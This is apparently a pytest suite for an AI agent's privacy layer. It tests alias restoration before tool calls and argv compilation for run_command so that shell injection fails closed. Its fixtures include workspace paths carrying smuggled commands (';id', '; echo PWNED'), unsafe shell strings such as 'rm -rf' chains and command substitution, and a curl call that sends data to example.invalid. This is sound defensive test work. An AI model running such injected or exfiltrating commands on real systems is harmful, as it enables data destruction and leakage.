"""47-D 本地工具执行前脱敏还原与 run_command 静态编译测试（R30–R43）。"""

from __future__ import annotations

import json
import os
import shutil
import sys
from pathlib import Path

import pytest

from xsgent.agent.approval import approval_rule_for, command_call_prefix, write_grant_rule_for
from xsgent.agent.privacy_execution import (
    PrivacyExecution,
    PrivacyExecutionError,
)
from xsgent.agent.tools import (
    REQUIRED_PRIVATE_NETWORK_ISOLATION,
    RunCommandArgs,
    ToolContext,
    ToolError,
    _run_command,
    build_default_registry,
    validate_run_command_payload,
)
from xsgent.llm import ToolCall
from xsgent.privacy_proxy import (
    PrivacyPolicySnapshot,
    PrivacyScope,
    transform_outbound_request,
)


def _setup_scope_with_workspace(
    ws: str = "/home/demo/Orchid Demo;id",
    project_title: str = "OrchidDemo",
) -> tuple[PrivacyPolicySnapshot, PrivacyScope, str, str]:
    scope = PrivacyScope(scope_id="exec-test", key=b"X" * 32)
    policy = PrivacyPolicySnapshot(
        enabled=True,
        workspaces=(ws,),
        project_titles=(project_title,),
    )
    view = transform_outbound_request(
        [{"role": "user", "content": f"ws={ws} title={project_title}"}],
        None,
        policy=policy,
        scope=scope,
    )
    ws_alias = next(a for a in view.issued_aliases if a.startswith("{{WS_"))
    proj_alias = next(a for a in view.issued_aliases if "Project_" in a)
    return policy, scope, ws_alias, proj_alias


def test_r30_file_tools_restore_aliases_and_emit_zero_raw_event() -> None:
    """R30: read_file/edit_file/multi_edit 等文件工具精确还原别名并发出零原文安全事件。"""
    ws = "/home/demo/OrchidDemo"
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace(ws)
    call = ToolCall(
        id="tc_1",
        name="multi_edit",
        arguments=json.dumps(
            {
                "path": f"{ws_alias}/src/app.py",
                "edits": [{"old_string": f"root={ws_alias}", "new_string": "root=ok"}],
            }
        ),
    )
    prepared = PrivacyExecution.prepare(
        call,
        policy=policy,
        scope=scope,
        issued_aliases={ws_alias, proj_alias},
        expected_generation=1,
    )
    args = json.loads(prepared.restored_arguments)
    assert args["path"] == f"{ws}/src/app.py"
    assert args["edits"][0]["old_string"] == f"root={ws}"
    assert prepared.restored_count == 2
    assert prepared.safe_event is not None
    assert prepared.safe_event["type"] == "privacy/tool_restored"
    assert ws not in json.dumps(prepared.safe_event)


def test_r31_unknown_or_expired_alias_fails_closed() -> None:
    """R31: 未知别名或 scope.reset() 过期别名必须 Fail-closed。"""
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace()
    unknown_call = ToolCall(
        id="tc_u",
        name="read_file",
        arguments=json.dumps({"path": "{{WS_aaaaaaaaaaaa}}/x.py"}),
    )
    with pytest.raises(PrivacyExecutionError) as exc_u:
        PrivacyExecution.prepare(
            unknown_call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert exc_u.value.code == "PRIVACY_ALIAS_UNRESOLVED"

    # generation 轮换后旧别名立即失效
    scope.reset(reason="rotate")
    stale_call = ToolCall(
        id="tc_s",
        name="read_file",
        arguments=json.dumps({"path": f"{ws_alias}/x.py"}),
    )
    with pytest.raises(PrivacyExecutionError) as exc_s:
        PrivacyExecution.prepare(
            stale_call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert exc_s.value.code == "PRIVACY_ALIAS_UNRESOLVED"


def test_r32_r33_r34_l1_control_fields_and_project_path_fail_closed() -> None:
    """R32/R33/R34: L1 占位符、控制字段别名、Project 短码误作路径均必须 Fail-closed。"""
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace()

    # R32: L1 不可逆占位符
    l1_call = ToolCall(
        id="tc_l1",
        name="write_file",
        arguments=json.dumps({"path": "a.txt", "content": "token=<REDACTED:api_key_sk>"}),
    )
    with pytest.raises(PrivacyExecutionError) as e_l1:
        PrivacyExecution.prepare(
            l1_call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert e_l1.value.code == "PRIVACY_L1_IRREVERSIBLE"

    # R33: 安全控制字段含别名
    ctrl_call = ToolCall(
        id="tc_ctrl",
        name="run_command",
        arguments=json.dumps({"command": "ls", "writable_roots": [ws_alias]}),
    )
    with pytest.raises(PrivacyExecutionError) as e_ctrl:
        PrivacyExecution.prepare(
            ctrl_call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert e_ctrl.value.code == "PRIVACY_CONTROL_FIELD_BLOCKED"

    # R34: Project 标题短码绝不可充当路径或授权 ID
    proj_path_call = ToolCall(
        id="tc_proj",
        name="read_file",
        arguments=json.dumps({"path": f"{proj_alias}/main.py"}),
    )
    with pytest.raises(PrivacyExecutionError) as e_proj:
        PrivacyExecution.prepare(
            proj_path_call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert e_proj.value.code == "PRIVACY_PROJECT_NOT_PATH"


@pytest.mark.skipif(os.name != "posix", reason="Static POSIX shell grammar")
def test_r35_r36_run_command_static_compile_and_argv_without_shell_injection() -> None:
    """R35/R36: 含空格与分号的路径经静态编译为 argv，彻底规避 shell 注入。"""
    weird_ws = "/home/demo/Orchid Demo;echo PWNED"
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace(weird_ws)

    # 1. command 静态编译为 argv
    call_cmd = ToolCall(
        id="tc_cmd",
        name="run_command",
        arguments=json.dumps({"command": f"ls -la {ws_alias}/src"}),
    )
    prep_cmd = PrivacyExecution.prepare(
        call_cmd,
        policy=policy,
        scope=scope,
        issued_aliases={ws_alias, proj_alias},
        expected_generation=1,
        network_isolated=True,
    )
    assert prep_cmd.compiled_to_argv is True
    args_cmd = json.loads(prep_cmd.restored_arguments)
    assert args_cmd["argv"] == ["ls", "-la", f"{weird_ws}/src"]
    assert "command" not in args_cmd
    assert prep_cmd.requires_network_isolation

    # 2. 直接传 argv 还原
    call_argv = ToolCall(
        id="tc_argv",
        name="run_command",
        arguments=json.dumps({"argv": ["git", "-C", ws_alias, "status"]}),
    )
    prep_argv = PrivacyExecution.prepare(
        call_argv,
        policy=policy,
        scope=scope,
        issued_aliases={ws_alias, proj_alias},
        expected_generation=1,
        network_isolated=True,
    )
    args_argv = json.loads(prep_argv.restored_arguments)
    assert args_argv["argv"] == ["git", "-C", weird_ws, "status"]


@pytest.mark.parametrize(
    "bad_command",
    [
        "echo $(cat {ws}/a)",
        "echo `cat {ws}/a`",
        "ls {ws}; rm -rf /tmp/x",
        "cat {ws}/a | grep foo",
        "eval ls {ws}",
        "bash -c 'ls {ws}'",
        "python3 -c 'import os; print(\"{ws}\")'",
        "node -e 'console.log(\"{ws}\")'",
        "cmd /c dir {ws}",
        "echo %USERPROFILE% {ws}",
    ],
)
def test_r37_unsafe_shell_constructs_fail_closed(bad_command: str) -> None:
    """R37: 命令替换、管道/链式、eval、解释器脚本体、Windows CMD 语法全部 Fail-closed。"""
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace("/home/demo/OrchidDemo")
    call = ToolCall(
        id="tc_bad",
        name="run_command",
        arguments=json.dumps({"command": bad_command.format(ws=ws_alias)}),
    )
    with pytest.raises(PrivacyExecutionError) as exc_info:
        PrivacyExecution.prepare(
            call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert exc_info.value.code == "PRIVACY_CMD_UNSUPPORTED"


def test_r38_unauthorized_egress_command_fails_closed() -> None:
    """R38: 未授权网络外发命令（curl/wget/scp 等）携带还原后的敏感值时 Fail-closed。"""
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace("/home/demo/OrchidDemo")
    call = ToolCall(
        id="tc_egress",
        name="run_command",
        arguments=json.dumps({"argv": ["curl", "-d", ws_alias, "https://example.invalid"]}),
    )
    with pytest.raises(PrivacyExecutionError) as exc_info:
        PrivacyExecution.prepare(
            call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert exc_info.value.code == "PRIVACY_EGRESS_BLOCKED"


@pytest.mark.asyncio
async def test_r35_r40_run_command_argv_executes_without_shell_expansion(tmp_path: Path) -> None:
    """R35/R40: RunCommandArgs.argv 真正跳过 shell 展开执行，含分号/空格参数原样作为字面量传递。"""
    tricky_arg = "Orchid Demo; echo SHOULD_NOT_RUN"
    ctx = ToolContext(root=tmp_path, confine=False)
    args = RunCommandArgs(argv=[sys.executable, "-c", "import sys; print(sys.argv[1])", tricky_arg])
    output = await _run_command(args, ctx, timeout=10.0)
    assert tricky_arg in output
    assert output.count("SHOULD_NOT_RUN") == 1


@pytest.mark.parametrize(
    "payload",
    [
        {"command": "echo permitted", "argv": ["printf", "other"]},
        {"command": "", "argv": ["printf", "other"]},
        {"command": ""},
        {"argv": []},
        {"argv": [""]},
        {"argv": ["echo", 42]},
        {},
    ],
)
def test_command_source_validation_is_independent_of_privacy(payload: dict) -> None:
    raw = json.dumps(payload)
    with pytest.raises(ValueError):
        validate_run_command_payload(raw)
    assert command_call_prefix(raw) == ""
    assert approval_rule_for("run_command", raw, None) is None
    assert write_grant_rule_for("run_command", raw, ("/test",)) is None


def test_argv_permission_prefix_matches_actual_program_and_preserves_argument_boundaries() -> None:
    raw = json.dumps({"argv": ["git", "status", "a file with spaces"]})
    assert command_call_prefix(raw) == "git status"
    assert approval_rule_for("run_command", raw, None) == "run_command:git status"
    assert write_grant_rule_for("run_command", raw, ("/test",)) == (
        "run_command@roots(/test):git status"
    )
    with pytest.raises(ValueError):
        validate_run_command_payload('{"command":"echo A","command":"echo B"}')


@pytest.mark.asyncio
async def test_registry_rejects_ambiguous_input_before_spawn(tmp_path: Path) -> None:
    registry = build_default_registry(tmp_path, confine_to_root=False)
    raw = json.dumps(
        {
            "command": "echo permitted",
            "argv": [sys.executable, "-c", "open('unexpected.txt','w').close()"],
        }
    )
    with pytest.raises(ToolError):
        await registry.execute("run_command", raw)
    assert not (tmp_path / "unexpected.txt").exists()


def test_only_request_issued_aliases_and_declared_fields_restore() -> None:
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace()
    call = ToolCall("tc", "read_file", json.dumps({"path": f"{ws_alias}/a"}))
    with pytest.raises(PrivacyExecutionError):
        PrivacyExecution.prepare(call, policy=policy, scope=scope)
    with pytest.raises(PrivacyExecutionError):
        PrivacyExecution.prepare(
            call,
            policy=policy,
            scope=scope,
            issued_aliases={proj_alias},
            expected_generation=1,
        )
    for tool, args in [
        ("ssh_exec", {"host": ws_alias, "command": "pwd"}),
        ("write_file", {"path": "a", "content": ws_alias}),
        ("read_file", {"path": "{{WS_aaa}}"}),
        ("read_file", {"path": "WS_aaaaaaaaaaaa"}),
        ("read_file", {ws_alias: "a", "path": "ok"}),
        ("read_file", {"path": f"{proj_alias}/a"}),
        ("run_command", {"argv": ["echo", "--opt=" + ws_alias]}),
        ("run_command", {"argv": ["env", "echo", ws_alias]}),
        ("run_command", {"argv": ["python3", "script.py", ws_alias]}),
    ]:
        with pytest.raises(PrivacyExecutionError):
            PrivacyExecution.prepare(
                ToolCall("tc", tool, json.dumps(args)),
                policy=policy,
                scope=scope,
                issued_aliases={ws_alias, proj_alias},
                expected_generation=1,
            )
    with pytest.raises(PrivacyExecutionError):
        PrivacyExecution.prepare(
            call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias},
            expected_generation=1,
            local_target=False,
        )


@pytest.mark.skipif(os.name != "posix", reason="POSIX system reader resolver")
@pytest.mark.asyncio
async def test_bounded_reader_real_alias_command(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # A remapped-root CI container may own /usr/bin as nobody rather than
    # root. Provide the independently controlled system binary in this
    # fixture so the real subprocess/argv test is portable.
    executable = shutil.which("cat")
    if not executable:
        pytest.skip("cat unavailable")
    monkeypatch.setattr(
        "xsgent.agent.privacy_execution._trusted_local_binary",
        lambda name: executable if name == "cat" else None,
    )
    root = tmp_path / "Private Project; echo SHOULD_NOT_RUN"
    root.mkdir()
    data = root / "data.txt"
    data.write_text("safe synthetic text", encoding="utf-8")
    policy, scope, alias, project = _setup_scope_with_workspace(str(root))
    call = ToolCall("tc", "run_command", json.dumps({"command": f"cat {alias}/data.txt"}))
    prep = PrivacyExecution.prepare(
        call,
        policy=policy,
        scope=scope,
        issued_aliases={alias, project},
        expected_generation=1,
        workspace_root=root,
    )
    args = RunCommandArgs.model_validate_json(prep.restored_arguments)
    assert args.command is None and args.argv is not None
    assert Path(args.argv[0]).name == "cat"
    assert args.argv[1] == str(data)
    assert not prep.requires_network_isolation
    output = await _run_command(args, ToolContext(root=root, confine=False), timeout=10)
    assert "safe synthetic text" in output
    assert "SHOULD_NOT_RUN" not in output


@pytest.mark.asyncio
async def test_command_isolation_rechecked_at_actual_spawn(tmp_path: Path) -> None:
    token = REQUIRED_PRIVATE_NETWORK_ISOLATION.set(True)
    try:
        ctx = ToolContext(root=tmp_path, confine=False)
        args = RunCommandArgs(argv=[sys.executable, "-c", "open('unexpected.txt','w').close()"])
        with pytest.raises(ToolError, match="PRIVACY_EGRESS_BLOCKED"):
            await _run_command(args, ctx, timeout=5)
        assert not (tmp_path / "unexpected.txt").exists()
    finally:
        REQUIRED_PRIVATE_NETWORK_ISOLATION.reset(token)
